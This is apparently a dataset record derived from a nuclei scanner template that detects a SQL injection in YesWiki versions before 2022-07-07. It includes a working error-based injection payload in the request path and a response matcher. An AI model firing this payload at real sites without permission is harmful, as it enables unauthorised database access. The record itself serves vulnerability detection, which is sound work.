# Slot: 2bdc756ec1eebc19
## Domain
security/nuclei/critical

## Invariant
YesWiki <2022-07-07 - SQL Injection

## Context
tags: yeswiki, sqli, huntr, vuln
cwe: CWE-89
provenance: nuclei-templates/http/vulnerabilities/other/yeswiki-sql.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/?PagePrincipale/rss&id=1%27+and+extractvalue(0x0a,concat(0x0a,(select+concat_ws(0x207c20,md5({{num}}),1,user()))))--+-']

## Gate
- word part=body values=['c8c605999f3d8352d7bb792cf3f'] cond=or
- status part=body values=[200] cond=or

## Embedding
5Ov2ABLx//z58gL2DwIG//0B//IIAQTz+QkH8gDJ/PL++AP+/Pj2CwwI7wUAAv3+AgL89OwPCusaEgMOCg/bD/kA+/L/Cv/59RQN+wIDBf4BBP7t/APzCg8L9/Ec/PQM//n1f/cD8AAK/gLnDAAH9xLzAfUiC/4DAwMGEwoFAhEECgf/7gH4/ATtA/Pt5QL28RL6+e7z8hr2AfQXCwrw6fXp8Rz/5foLAAwF/vb2Avz8CAEMAgAAD/sE7wUSA/n37f0A8Q8NBPIhCusIAfr97AjwAwsEE/b6/An8BfgE8JcI9f/l7vn5+xgIF/npCQ0E9e8DAwEB7Af/LRQE+hEB+OkQ/fsKBgLz+PjlEP76+wsLAxsDHQH17QYIERMA7/MK+wz6GPzkIQECAwv98QMQAgEHBAobAhAeAv3/+eoQ96wADhL7/B3o7+8JD/wM+AgH8AEC/f0vFwsEBBYBD+v4CgkHFvkE//T5G/wIDe8H6QIEBw33/PwHD/X2//0NCRXu

## Metadata
- source: marked
- severity: critical
